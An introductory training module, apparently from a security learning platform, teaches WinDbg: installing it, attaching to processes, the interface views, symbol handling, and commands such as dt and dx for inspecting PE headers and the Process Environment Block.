<!-- htb-academy-module: 300 -->

# Introduction to WinDbg

---

## Debugger

A debugger is a software that helps developers analyze, test, and troubleshoot programs by allowing them to inspect and control the execution of code. It lets us pause execution, step through code line-by-line, inspect variables, and examine memory to identify bugs or understand program behavior. [WinDbg](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/), short for `Windows Debugger`, is a powerful debugger for Windows, widely used for both user-mode (application) and kernel-mode (operating system) debugging. The debugger attaches to a target, which could be a user-mode process (an application), a kernel (the operating system core), or a crash dump file. For a running process, the debugger uses Windows Debugging API such as [DebugActiveProcess](https://learn.microsoft.com/en-us/windows/win32/api/debugapi/nf-debugapi-debugactiveprocess) to hook into the process. For kernel debugging, it communicates with the OS kernel via specific protocols (e.g., network, serial cable, or local mode).

The diagram below shows the debugging modes. We have a Host Machine (running WinDbg) which attaches to a process’s memory and controlling execution. It can also perform local kernel debugging and remote kernel debugging on a target host.

![Diagram of a debugging setup: Host machine runs WinDbg, connects to a remote machine for kernel debugging. Local kernel reads memory; debugger downloads .pdb files from a symbol server. User process is debugged with breakpoints. Connection options: NET, COM, Serial port, USB. Remote kernel allows full control.](images/module-300-018.png)

WinDbg uses Microsoft’s debugging engine (DbgEng.dll) and supports both user-mode and kernel-mode debugging. It provides a command-line interface (with commands like bp for breakpoints, g for go, k for stack trace) and a GUI for ease of use. It relies heavily on symbols (debug information in .pdb files) to map binary code to source code, making it easier to understand variables and functions.


## WinDbg

`WinDbg` is the official debugger for the Windows operating system. It is developed and maintained by Microsoft. Beyond its traditional role in assisting developers of applications or drivers during their development, it has also become a useful tool for malware analysts, vulnerability researchers, exploit developers, and reverse engineers.

Although WinDbg has become the debugging standard on Windows, its older version featured a UI that evolved significantly over the debugger's versions but increasingly failed to provide user-friendly ergonomics over time, especially on recent Windows versions. The interface became somewhat outdated and cumbersome:

![WinDbg interface showing disassembly, memory, and processes. Disassembly window highlights a syscall instruction. Memory window displays hexadecimal data. Processes window lists threads for PowerShell.](images/module-300-017.png)

It is in this context that Microsoft completely overhauled the user interface by releasing [WinDbgX](https://en.wikipedia.org/wiki/WinDbg), which is now the version referred to when discussing WinDbg:

![WinDbg interface with command, disassembly, and memory windows. Command window shows assembly instructions for CreateDialogParamW. Disassembly window highlights current instruction. Memory window displays hexadecimal data. Debugging controls are visible at the top.](images/module-300-016.png)

---

## Installing WinDbg

WinDbg can be installed either from the [Microsoft Store](https://apps.microsoft.com/detail/9pgjgd53tn86?hl=en-US&gl=US) or directly from the [Microsoft website](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/).</a>

![WinDbg app page showing logo, screenshots, and description. Features include modern visuals, faster windows, and Time Travel Debugging. Rated 4.6 stars. Compatible with Windows 10 Pro and Home.](images/module-300-015.png)

The graphical interface of WinDbg offers a comprehensive range of features organized intuitively to facilitate the debugging process. Let's explore some of the essential views offered by this GUI.

![WinDbg interface with no active debugging session. Toolbar includes controls for stepping and debugging. Command window states "Debuggee not connected." Locals and Threads panels are empty.](images/module-300-014.png)

## Selecting a Process to Debug

Let’s start from the beginning by choosing a process to debug. There are actually two ways to do this:

- `Launch a new process in debugger`
- `Attach debugger to a running process`

We'll see how this can be done.

1. We can create a process that will be automatically debugged from WinDbg. To do this, we can go to `File`, select "`Start Debugging`", and choose between "`Launch Executable`" or "`Launch Executable (Advanced)`" for more parameters, including arguments, target architecture, and enabling Time Travel Debugging (more on this later).

![Start debugging menu with options: Launch executable, Launch executable (advanced), Attach to process, Open dump file, Open trace file, Connect to remote debugger. Advanced launch supports Time Travel Debugging. Fields for executable path, arguments, start directory, and target architecture. Options to debug child processes and record with Time Travel Debugging.](images/module-300-013.png)

2. We can also attach the debugger to a running process by selecting "`Attach to Process`", which will pause the process and transfer control of its execution to the debugger.

![Start debugging menu with options: Launch executable, Attach to process, Open dump file. Process list shows running applications like chrome.exe and RuntimeBroker.exe with details like PID, platform, and command line.](images/module-300-012.png)

If we choose to launch a process from the debugger, the debugger will position itself at the very beginning of the process initialization flow (i.e., at the level of [LdrInitializeThunk](https://web.archive.org/web/20260112073054/http://www.nynaeve.net/?p=205)) and take control:

![Animated GIF of WinDbg interface showing the process of launching and attaching to a process for debugging. Steps include selecting an executable, configuring options, and starting the debugging session.](images/module-300-011.gif)

When attaching the debugger to a running process, it will interrupt the process by invoking the `DbgUiRemoteBreakin()` function:

![Animated GIF of WinDbg interface demonstrating how to debug a specific process by entering its PID. Steps include accessing the attach process menu, inputting the PID, and initiating the debugging session.](images/module-300-010.gif)

For any of the functions we will discuss later, more information about them can be obtained using the [.hh](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-hh--open-html-help-file-) command followed by the function name. In the following example, we will retrieve the documentation for the [!address](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-address) command:

![Animated GIF of WinDbg interface showing the use of the help command. The user types the command to access available debugging commands and their descriptions.](images/module-300-009.gif)

We can use the [.cls](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-cls--clear-screen-) command to clear the console's contents.

![Animated GIF of WinDbg interface demonstrating the use of the cls command to clear the console window.](images/module-300-008.gif)

We can stop the execution flow of a process being debugged by either pressing "`Break`" or using the `Alt+Del` combination. The execution flow can then be resumed with the [g](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/g--go-) command:

![Animated GIF of WinDbg interface showing how to pause and resume a debugging session using toolbar controls.](images/module-300-007.gif)

---

## WinDbg Views

WinDbg is composed of different panes called "`views`", and each one of them serves a specific purpose in debugging a program. We will start off by explaining the views that we will be using.

- `Command View`: This view is where we interact with the debugger through various commands and expressions that we will explore throughout this module.

	![WinDbg command window displaying module load information and a break instruction exception. Lists loaded DLLs and shows a breakpoint at ntdll!RtlpDoDebuggerBreak+0x30.](images/module-300-006.png)

- `Registers View`: It displays the state of the CPU registers for the current thread (we will later see how to switch threads). We can enable or disable the display of various register groups (User, SIMD, Floating Point, CET) by right-clicking. 
	
	![WinDbg registers window displaying CPU register values, including RAX, RBX, and others. EFLAGS and error values are shown. A menu indicates options for User, SIMD, FloatingPoint, and CET are selected.](images/module-300-005.png)

- `Disassembly View`: It provides a view of the instructions executed by the execution flow of the program being debugged. [@$scopeip](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/pseudo-register-syntax#automatic-pseudo-registers) is a variable that gives the address of the instruction pointer (RIP), or the address of the current instruction. However, we can also specify a different address.
	
	![WinDbg disassembly window showing assembly instructions for ntdll!LdrpDoDebuggerBreak. Instructions include sub, and, mov, call, test, and jmp. The current instruction is highlighted.](images/module-300-004.png)

- `Threads View`: It provides a list of the threads currently running in the debugged process. It also shows the current address where the execution flow of each thread is located.
	
	![Threads window showing a list of threads with TID, Index, and Thread details. Includes PE_Injector!mainCRTStartup and multiple ntdll!TppWorkerThread entries.](images/module-300-003.png)

- `Call Stack View`: It provides the call stack state of the current thread. It includes details such as `Child-SP`, which is the value of the stack pointer (RSP), as well as the address of the function to which the frame's RSP points.
	
	![Stack window displaying call stack information with Frame Index, Call Site, Child-SP, and Return Address. Includes entries like ntdll!LdrpDoDebuggerBreak+0x30 and ntdll!LdrpInitializeProcess+0x1eda.](images/module-300-002.png)

- `Memory View`: It provides a view of the data contained in memory at a specific point during execution. We can specify an address, just like in the Disassembly View.
	
	![Memory window displaying hexadecimal data and corresponding ASCII characters. Address range starts at 00007FFC9620690. Data includes various byte values and their ASCII interpretations.](images/module-300-001.png)
	
---

## Debugging Symbols

Microsoft provides a public symbol server that hosts symbols for debugging purposes. These symbols are essential for debugging as they map memory addresses to meaningful names. If everything goes well, when launching a process or attaching to one, WinDbg automatically loads the symbol files from Microsoft's public server without requiring any manual intervention. We can use ``!sympath`` to check the Microsoft public server link:

```shell
0:013> !sympath

Symbol search path is: srv*;SRV*C:\Symbols*http://msdl.microsoft.com/download/symbols
Expanded Symbol search path is: cache*;SRV*https://msdl.microsoft.com/download/symbols;srv*c:\symbols*http://msdl.microsoft.com/download/symbols
```

We can search for specific function symbols using the [x](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/x--examine-symbols-) command, which accepts wildcards. Here, we're looking for all functions within `ntdll.dll`:

```shell
0:013> x ntdll!*

00007ff8`70a9aebc ntdll!RtlpHpVaMgrRangeCreate (void)
00007ff8`70ace3a0 ntdll!RtlFindLastBackwardRunClear (void)
<SNIP>
```

It is important to note that almost all structure symbols are prefixed with an underscore `_`. Therefore, we can search for all structures contained in `ntdll.dll` using the following command:

```shell
0:013> dt ntdll!_*

ntdll!_ARM64_FPCR_REG
ntdll!_ARM64_FPSR_REG
ntdll!_AMD64_MXCSR_REG
<SNIP>
```

We can also search for the closest symbol to a specific address using the [ln](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/ln--list-nearest-symbols-) command. For example, to find the symbol associated with the function containing the address `00007ff8'7014ef54`:

```shell
0:013> ln 00007ff8`7014ef54

<SNIP>
(00007ff8`7014ef50)   USER32!CreateDialogParamW+0x4   |  (00007ff8`7014efe4)   USER32!xxxLBShowHideScrollBars
```

The [ld](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/ld--load-symbols-) command allows us to load the symbols for a specific module. Here, we are reloading the symbols for all modules:

```shell
0:013> ld *

Symbols already loaded for Microsoft_PowerShell_ConsoleHost_resources
Symbols already loaded for System_Management_Automation_resources
Symbols already loaded for mscorlib_resources
<SNIP>
```

The same action can be performed using the [.reload](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-reload--reload-module-) command:

```shell
0:013> .reload

Reloading current modules
................................................................
```

In case of issues with symbols, we can reset the link to Microsoft's public symbol server using the [.symfix](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-symfix--set-symbol-store-path-) command while specifying the directory where the symbols should be cached. By default, WinDbg uses `C:\Symbols` as the cache directory:

```shell
0:013> .symfix C:\Symbols
```

The files retrieved from Microsoft's public symbol server are [PDB files](https://en.wikipedia.org/wiki/Program_database), a type of file that contains various debugging information about a module. In the `C:\Symbols\` directory, we will find all the PDB files downloaded from the public server. Each one of them is associated with a specific module:

```shell
C:\> dir C:\Symbols

17/02/202X  18:42    <DIR>          .
24/02/202X  13:01    <DIR>          advapi32.pdb
17/02/202X  18:38    <DIR>          apphelp.pdb
04/01/202X  18:15    <DIR>          apphost.pdb
09/02/202X  20:07    <DIR>          AsUpIO64.pdb
17/02/202X  18:36    <DIR>          bcrypt.pdb
17/02/202X  18:38    <DIR>          bcryptprimitives.pdb
13/11/202X  15:39    <DIR>          BTAGService.pdb
24/02/202X  13:01    <DIR>          combase.pdb
<SNIP>
```

In this module, when we'll spawn the target (VM) in the interactive sections, we'll see two machines.

- `ACADEMY-WINDBG-ANALYSIS`: This is the Main target (VM), where we'll perform debugging on applications/processes running on the local machine. Additionally, we'll debug the local Windows kernel on the same machine as WinDbg is running. We'll also perform the remote kernel debugging of the second machine from this VM. 
- `ACADEMY-WINDBG-REMOTE`: This is the The remote system which needs to be booted with special debug settings. We'll use it for debugging the remote kernel of this remote system from our local machine (ACADEMY-WINDBG-ANALYSIS).

![Section for answering questions to earn cubes. Lists targets for WinDbg (debugger) and Remote VM (debuggee) with IP addresses. Option to download VPN connection file.](images/module-300-019.png)


# Structures, Modules, Functions related Commands

WinDbg provides a wide range of debugging commands covering data formatting, structure inspection, and execution control. Let's explore some essential commands that will be particularly useful later. The goal here is not to go through every command available in the debugger but rather to focus on the most relevant ones for this module.



<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **ToDebug.exe Sample**: `C:\Tools\windbg-module\ToDebug.exe`

**Note**: WinDbg shortcut is placed on the desktop in the target (VM).


---

We will begin by attaching the debugger to a running process, such as `powershell.exe`, or by starting a process from the WinDbg menu. Let's explore some of these commands.


---

## Expressions, Structures & Types

### ? (Evaluate Expression)

The [?](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/---evaluate-expression-) command is used to evaluate expressions and display their results. It's a versatile command that can be used for various purposes, such as checking the value of variables, addresses, or expressions, and performing simple arithmetic or logical operations.

The three basic formats (hexadecimal, decimal and binary) can each be represented as follows (in order):

```shell
0:000> ? 0x17
Evaluate expression: 23 = 00000000`00000017

0:000> ? 0n23
Evaluate expression: 23 = 00000000`00000017

0:000> ? 0y10111
Evaluate expression: 23 = 00000000`00000017
```

Here, we want to obtain the result of an arithmetic operation composed of decimal numbers: 

```shell
0:000> ? 9 + (5 * 3) - 4
Evaluate expression: 20 = 00000000`00000014
```

We can also use hexadecimal values:

```shell
0:009> ? 0x7 + 0x3
Evaluate expression: 10 = 00000000`0000000a
```

In the same way, we can evaluate expressions composed of binary values: 

```shell
0:009> ? 0y111111
Evaluate expression: 63 = 00000000`0000003f

0:009> ? 0y010110 & 0y101001
Evaluate expression: 0 = 00000000`00000000

0:009> ? 0y010110 | 0y101001
Evaluate expression: 63 = 00000000`0000003f
```

### ?? (Evaluate C++ Expression)

Unlike the `?` command, the [??](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/----evaluate-c---expression-) command is used to evaluate expressions in accordance with C++ expression rules. It enables the use of some of the language's types and operators.

```shell
0:009> ?? (unsigned int64)0xABABABABDEADBEEF
unsigned int64 0xabababab`deadbeef

0:009> ?? (unsigned long)0xABABABABDEADBEEF
unsigned long 0xdeadbeef

0:009> ?? (unsigned short)0xABABABABDEADBEEF
unsigned short 0xbeef
```

We can also use the C-related [sizeof](https://learn.microsoft.com/en-us/cpp/cpp/sizeof-operator?view=msvc-170) operator to obtain the size in bytes of a data structure or a given type:

```shell
0:009> ?? sizeof(int64)
unsigned int64 8

0:000> ?? sizeof(ntdll!_PEB)
unsigned int64 0x7d0

0:009> ?? (int)sizeof(ntdll!_EVENT_RECORD)
int 0n112
```

We can even read the characters stored in a memory space by interpreting the address as an array of characters. In this case, the address `0x00007ff6d5220000` points to the base of an image in memory, which follows the PE format:

```shell
0:000> ?? (char*)0x00007ff6`d5220000
char * 0x00007ff6`d5220000

 "MZ???"
```

One way of obtaining a process's image base address is to get the value of the `ImageBaseAddress` member within the process's PEB using [!peb](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-peb) (more on this later).

```shell
0:024> !peb

PEB at 000000a7c0d45000
    InheritedAddressSpace:    No
    ReadImageFileExecOptions: No
    BeingDebugged:            Yes
    ImageBaseAddress:         00007ff686670000  <-----	
```

## dt (Display Type)

The [dt](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/dt--display-type-) command is used to display the layout and contents of data structures. It works with any data type provided in the symbol files loaded into the debugger. This command is very helpful for examining structures, classes, and unions. Here, we want to have a detailed view of the members of the [LIST_ENTRY](https://learn.microsoft.com/en-us/windows/win32/api/ntdef/ns-ntdef-list_entry) structure:

```shell
0:003> dt _LIST_ENTRY
ntdll!_LIST_ENTRY

   +0x000 Flink            : Ptr64 _LIST_ENTRY
   +0x008 Blink            : Ptr64 _LIST_ENTRY
```

`LIST_ENTRY` is a structure representing an entry in a doubly linked list, consisting of two members: `Flink` and `Blink`, which are both pointers to the next and previous elements, respectively.

Here, with the `-r1` option, we would like to display the members of this structure with a recursion level of 1, i.e., display the structure's members and their first-level sub-members:

```shell
0:009> dt -r1 _LIST_ENTRY
ntdll!_LIST_ENTRY

   +0x000 Flink            : Ptr64 _LIST_ENTRY
      +0x000 Flink            : Ptr64 _LIST_ENTRY
      +0x008 Blink            : Ptr64 _LIST_ENTRY
   +0x008 Blink            : Ptr64 _LIST_ENTRY
      +0x000 Flink            : Ptr64 _LIST_ENTRY
      +0x008 Blink            : Ptr64 _LIST_ENTRY
```

The same applies to the `-r2` option, which displays members and their first- and second-level sub-members:

```shell
0:009> dt -r2 _LIST_ENTRY
ntdll!_LIST_ENTRY

   +0x000 Flink            : Ptr64 _LIST_ENTRY
      +0x000 Flink            : Ptr64 _LIST_ENTRY
         +0x000 Flink            : Ptr64 _LIST_ENTRY
         +0x008 Blink            : Ptr64 _LIST_ENTRY
      +0x008 Blink            : Ptr64 _LIST_ENTRY
         +0x000 Flink            : Ptr64 _LIST_ENTRY
         +0x008 Blink            : Ptr64 _LIST_ENTRY
   +0x008 Blink            : Ptr64 _LIST_ENTRY
      +0x000 Flink            : Ptr64 _LIST_ENTRY
         +0x000 Flink            : Ptr64 _LIST_ENTRY
         +0x008 Blink            : Ptr64 _LIST_ENTRY
      +0x008 Blink            : Ptr64 _LIST_ENTRY
         +0x000 Flink            : Ptr64 _LIST_ENTRY
         +0x008 Blink            : Ptr64 _LIST_ENTRY 
```

Displaying in detail the components of the `IMAGE_DOS_HEADER` structure can be done using the `dt` command, which represents the first header of a [Portable Executable (PE) Object](https://en.wikipedia.org/wiki/Portable_Executable).

```shell
lkd> dt _IMAGE_DOS_HEADER
nt!_IMAGE_DOS_HEADER

   +0x000 e_magic          : Uint2B
   +0x002 e_cblp           : Uint2B
   +0x004 e_cp             : Uint2B
   +0x006 e_crlc           : Uint2B
   +0x008 e_cparhdr        : Uint2B
   +0x00a e_minalloc       : Uint2B
   +0x00c e_maxalloc       : Uint2B
   +0x00e e_ss             : Uint2B
   +0x010 e_sp             : Uint2B
   +0x012 e_csum           : Uint2B
   <SNIP>
```

The `dt` command also allows us to interpret a memory layout as being of a certain type. In the following example, we interpret the address `00007fff922f0000`, which points to the beginning of an image in memory in PE format, as being a pointer of type `_IMAGE_DOS_HEADER`.

```shell
0:009> dt _IMAGE_DOS_HEADER 00007fff`922f0000
ntdll!_IMAGE_DOS_HEADER

   +0x000 e_magic          : 0x5a4d
   +0x002 e_cblp           : 0x90
   +0x004 e_cp             : 3
   +0x006 e_crlc           : 0
   +0x008 e_cparhdr        : 4
   +0x00a e_minalloc       : 0
   +0x00c e_maxalloc       : 0xffff
   +0x00e e_ss             : 0
   +0x010 e_sp             : 0xb8
   +0x012 e_csum           : 0
   +0x014 e_ip             : 0
   +0x016 e_cs             : 0
   +0x018 e_lfarlc         : 0x40
   +0x01a e_ovno           : 0
   +0x01c e_res            : [4] 0
   +0x024 e_oemid          : 0
   +0x026 e_oeminfo        : 0
   +0x028 e_res2           : [10] 0
   +0x03c e_lfanew         : 0n248
```

We can also display only the members we're interested in, such as `e_magic`, which holds information about the magic bytes (`0x5a4d`). In our particular case, it showcases the `MZ` ASCII representation of the executable file format, and `e_lfanew`, which stores the offset to the start of the NT header:

```shell
0:009> dt _IMAGE_DOS_HEADER 00007fff`922f0000 e_magic e_lfanew
ntdll!_IMAGE_DOS_HEADER
 
   +0x000 e_magic  : 0x5a4d
   +0x03c e_lfanew : 0n248
```


## dx (Display Expression)

The [dx](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/dx--display-visualizer-variables-) (*Display Expression* or *Display Debugger Object Model Expression*) command in WinDbg is a powerful tool used to evaluate expressions and display complex data structures, particularly those that involve type information provided by debugging symbols. In essence, `dx` replaces the use of `?`, `??`, and `dt` by combining their usage into a single command.

The result can be converted to the desired format as follows:

```shell
0:009> dx 64,x 
64,x             : 0x40             -> Hex

0:009> dx 0x40,d   
0x40,d           : 64               -> Dec

0:009> dx 64,b
64,b             : 0y1000000        -> Bin
```

The following table, [taken from Microsoft documentation](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/dx--display-visualizer-variables-#parameters), shows the range of available formats for displaying your expression results:

| Format specifier  | Description |
|-------------------|-------------|
| `,x`  | Display ordinals in hexadecimal |
| `,d`  | Display ordinals in decimal |
| `,o`  | Display ordinals in octal |
| `,b`  | Display ordinals in binary |
| `,en` | Display enums by name only (no value) |
| `,c`  | Display as single character (not a string) |
| `,s`  | Display 8-bit strings as ASCII quoted |
| `,sb` | Display 8-bit strings as ASCII unquoted |
| `,s8` | Display 8-bit strings as UTF-8 quoted |
| `,s8b` | Display 8-bit strings as UTF-8 unquoted |
| `,su`  | Display 16-bit strings as UTF-16 quoted |
| `,sub` | Display 16-bit strings as UTF-16 unquoted |
| `,!`  | Display objects in raw mode only (e.g. no NatVis) |
| `,#`  | Specify length of pointer/array/container as the literal value # (replace with numeric) |
| `,[<expression>]` | Specify length of pointer/array/container as the expression \<expression\> |
| `,nd` | Do not find the derived (runtype) type of the object. Display static value only |


The `dx` command can be used to evaluate various forms of expressions, taking advantage of C/C++ operators and the flexibility of data formats:

```shell
0:009> dx (void*)0xDEADBEEF & 0xFFFF0000
(void*)0xDEADBEEF & 0xFFFF0000 : 0xdead0000

0:009> dx sizeof(int[10]) / sizeof(int),d
sizeof(int[10]) / sizeof(int),d : 10

0:009> dx strcmp("Test", "Test") == 0
strcmp("Test", "Test") == 0 : true

0:009> dx strlen("Hello World!"),d
strlen("Hello World!"),d : 12

0:009> dx sizeof(nt!_PEB),d
sizeof(nt!_PEB),d : 2000

// Checks if a memory address is page-aligned  
0:009> dx ((void*)0x7fff93d50000) % 4096 == 0  
((void*)0x7fff93d50000) % 4096 == 0 : true
```

Unlike `dt`, when interpreting an address as a specific data type, we must specify to `dx` that we are evaluating a pointer, just as we would in C/C++.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Since they are hexadecimal values, addresses used with <code>dx</code> must always be prefixed with <code>0x</code>.</p>
    </div>
</div>

We will display the DOS header members for the module whose base address is `0x00007ff7aaad0000`. To achieve this, we will indicate to the command that the memory address `0x00007ff7aaad0000` should be interpreted as a pointer to an `_IMAGE_DOS_HEADER` structure:

```shell
0:009> dx ((_IMAGE_DOS_HEADER*)0x00007ff7aaad0000)

  [+0x000] e_magic          : 0x5a4d [Type: unsigned short]
    [+0x002] e_cblp           : 0x90 [Type: unsigned short]
    [+0x004] e_cp             : 0x3 [Type: unsigned short]
    [+0x006] e_crlc           : 0x0 [Type: unsigned short]
    [+0x008] e_cparhdr        : 0x4 [Type: unsigned short]
    [+0x00a] e_minalloc       : 0x0 [Type: unsigned short]
    [+0x00c] e_maxalloc       : 0xffff [Type: unsigned short]
    [+0x00e] e_ss             : 0x0 [Type: unsigned short]
    [+0x010] e_sp             : 0xb8 [Type: unsigned short]
    [+0x012] e_csum           : 0x0 [Type: unsigned short]
    [+0x014] e_ip             : 0x0 [Type: unsigned short]
    [+0x016] e_cs             : 0x0 [Type: unsigned short]
    [+0x018] e_lfarlc         : 0x40 [Type: unsigned short]
    [+0x01a] e_ovno           : 0x0 [Type: unsigned short]
    [+0x01c] e_res            [Type: unsigned short [4]]
    [+0x024] e_oemid          : 0x0 [Type: unsigned short]
    [+0x026] e_oeminfo        : 0x0 [Type: unsigned short]
    [+0x028] e_res2           [Type: unsigned short [10]]
    [+0x03c] e_lfanew         : 248 [Type: long]
```

As in C/C++, specific members of this pointed-to structure can be accessed as follows:

```shell
0:009> dx ((_IMAGE_DOS_HEADER*)0x00007ff7aaad0000)->e_magic

  ((_IMAGE_DOS_HEADER*)0x00007ff7aaad0000)->e_magic : 0x5a4d [Type: unsigned short]
```

The following expression checks that the NT header of a process begins with the signature “PE”, with `0x00007ff7aaad0000` being the base address of the process image, and the `e_lfanew` member providing the relative offset from this base address to locate the NT header. The final result is interpreted as a two-character array to contain the NT header signature:

```shell
0:009> dx (char[2])((_IMAGE_NT_HEADERS64*)(0x00007ff7aaad0000 + ((_IMAGE_DOS_HEADER*)0x00007ff7aaad0000)->e_lfanew))
  
(char[2])((_IMAGE_NT_HEADERS64*)(0x00007ff7aaad0000 + ((_IMAGE_DOS_HEADER*)0x00007ff7aaad0000)->e_lfanew))                 : "PE" [Type: char [2]]
```

We will later see how `dx` will be a powerful tool for analysis, formatting, and data aggregation, especially when we combine it with [LINQ methods](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/using-linq-with-the-debugger-objects).
  
---

## Runtimes Process Structures

The [Process Environment Block (PEB)](https://en.wikipedia.org/wiki/Process_Environment_Block) is a crucial user-mode data structure that provides essential information about a running process. Each running process has its own PEB, which serves as a central repository for various details related to the process's execution environment. This includes tracking the base addresses of loaded modules (such as DLLs and executables) and various pointers, such as those to the process heap, and maintaining information about the command line arguments and environment variables. 

The PEB is a highly prized target for malware, as this structure contains valuable information that can be used to spoof certain process details, such as its command line, potentially misleading a user or an inexperienced analyst.

[The PEB is also used by memory-injected artifacts](https://xacone.github.io/custom_shellcode.html), such as shellcodes, which require independence from their injection location ([Position-independent Code (PIC) principle](https://en.wikipedia.org/wiki/Position-independent_code)). These artifacts access the data exposed by the PEB to obtain native DLL locations and resolve the necessary function pointers to operate. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that in 64-bit architectures, the address of a process's PEB can be accessed at offset <code>0x60</code> of the <code>GS</code> <a href="https://en.wikipedia.org/wiki/X86_memory_segmentation">Segment Register</a>.</p>
    </div>
</div>

The details about a process's PEB can be obtained by using the ``!peb`` command:

```shell
0:027> !peb
PEB at 000000a7c0d45000
  
    InheritedAddressSpace:    No
    ReadImageFileExecOptions: No
    BeingDebugged:            Yes
    ImageBaseAddress:         00007ff686670000
    NtGlobalFlag:             0
    NtGlobalFlag2:            0
    Ldr                       00007fff93ed6440
    Ldr.Initialized:          Yes
    Ldr.InInitializationOrderModuleList: 000001f708a82530 . 000001f722ff7bf0
    Ldr.InLoadOrderModuleList:           000001f708a826b0 . 000001f722ff7bd0
    Ldr.InMemoryOrderModuleList:         000001f708a826c0 . 000001f722ff7be0
	<SNIP>
```

`@$peb` is a special built-in variable that contains a pointer to the PEB of the currently running process. By evaluating the value of the [@$peb](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/pseudo-register-syntax#automatic-pseudo-registers) variable with `?`, we obtain the base address of the PEB structure for the process that is being debugged:

```shell
0:027> ? @$peb

Evaluate expression: 720494678016 = 000000a7`c0d45000
```

For instance, we can use `dt` to inspect the PEB members by interpreting its address as being of type `nt!_PEB`. WinDbg uses the `<module>!<function name>` or `<module>!<structure name>` notation to indicate the module to which a function or structure belongs. The definition of `PEB` is contained in `ntdll`, which can be abbreviated as `nt`:

```shell
0:027> dt nt!_PEB @$peb
ntdll!_PEB
  
   +0x000 InheritedAddressSpace : 0 ''
   +0x001 ReadImageFileExecOptions : 0 ''
   +0x002 BeingDebugged    : 0x1 ''
   +0x003 BitField         : 0x4 ''
   +0x003 ImageUsesLargePages : 0y0
   +0x003 IsProtectedProcess : 0y0
   +0x003 IsImageDynamicallyRelocated : 0y1
   +0x003 SkipPatchingUser32Forwarders : 0y0
   +0x003 IsPackagedProcess : 0y0
   +0x003 IsAppContainer   : 0y0
   <SNIP>
```
  
Similarly, we can use the `dx` command. The difference is that `dx` recognizes that `@$peb` points to the PEB and will display the components of the structure by itself without having to explicitly specify its structure type:

```shell
0:027> dx @$peb
@$peb                 : 0xa7c0d45000 [Type: _PEB *]
  
    [+0x000] InheritedAddressSpace : 0x0 [Type: unsigned char]
    [+0x001] ReadImageFileExecOptions : 0x0 [Type: unsigned char]
    [+0x002] BeingDebugged    : 0x1 [Type: unsigned char]
    [+0x003] BitField         : 0x4 [Type: unsigned char]
    [+0x003 ( 0: 0)] ImageUsesLargePages : 0x0 [Type: unsigned char]
    [+0x003 ( 1: 1)] IsProtectedProcess : 0x0 [Type: unsigned char]
    [+0x003 ( 2: 2)] IsImageDynamicallyRelocated : 0x1 [Type: unsigned char]
    [+0x003 ( 3: 3)] SkipPatchingUser32Forwarders : 0x0 [Type: unsigned char]
    [+0x003 ( 4: 4)] IsPackagedProcess : 0x0 [Type: unsigned char]
    [+0x003 ( 5: 5)] IsAppContainer   : 0x0 [Type: unsigned char]
    [+0x003 ( 6: 6)] IsProtectedProcessLight : 0x0 [Type: unsigned char]
    <SNIP>
```

As for `dt`, the `-r` option used with the `dx` command specifies the recursion depth when displaying structures. This parameter controls how deeply the debugger will display nested structures and their members. 

The recursion depth level is set to 2 in the example below. We can see the top-level members of the PEB structure and, for some members that are themselves structures (like `_PEB_LDR_DATA`), their immediate first-degree members are also displayed. This allows you to get a more detailed view of the structure without having to manually drill down through each level:

```shell
0:000> dx -r2 @$peb
@$peb                 : 0xec67c51000 [Type: _PEB *]
  
    [+0x000] InheritedAddressSpace : 0x0 [Type: unsigned char]
    [+0x001] ReadImageFileExecOptions : 0x0 [Type: unsigned char]
    [+0x002] BeingDebugged    : 0x1 [Type: unsigned char]
    [+0x003] BitField         : 0x4 [Type: unsigned char]
    [+0x003 ( 0: 0)] ImageUsesLargePages : 0x0 [Type: unsigned char]
    [+0x003 ( 1: 1)] IsProtectedProcess : 0x0 [Type: unsigned char]
    [+0x003 ( 2: 2)] IsImageDynamicallyRelocated : 0x1 [Type: unsigned char]
    [+0x003 ( 3: 3)] SkipPatchingUser32Forwarders : 0x0 [Type: unsigned char]
    [+0x003 ( 4: 4)] IsPackagedProcess : 0x0 [Type: unsigned char]
    [+0x003 ( 5: 5)] IsAppContainer   : 0x0 [Type: unsigned char]
    [+0x003 ( 6: 6)] IsProtectedProcessLight : 0x0 [Type: unsigned char]
    [+0x003 ( 7: 7)] IsLongPathAwareProcess : 0x0 [Type: unsigned char]
    [+0x004] Padding0         [Type: unsigned char [4]]
        [0]              : 0x0 [Type: unsigned char]
        [1]              : 0x0 [Type: unsigned char]
        [2]              : 0x0 [Type: unsigned char]
        [3]              : 0x0 [Type: unsigned char]
    [+0x008] Mutant           : 0xffffffffffffffff [Type: void *]
    [+0x010] ImageBaseAddress : 0x7ff7b3130000 [Type: void *]
    [+0x018] Ldr              : 0x7ffe4f43c4c0 [Type: _PEB_LDR_DATA *]
        [+0x000] Length           : 0x58 [Type: unsigned long]
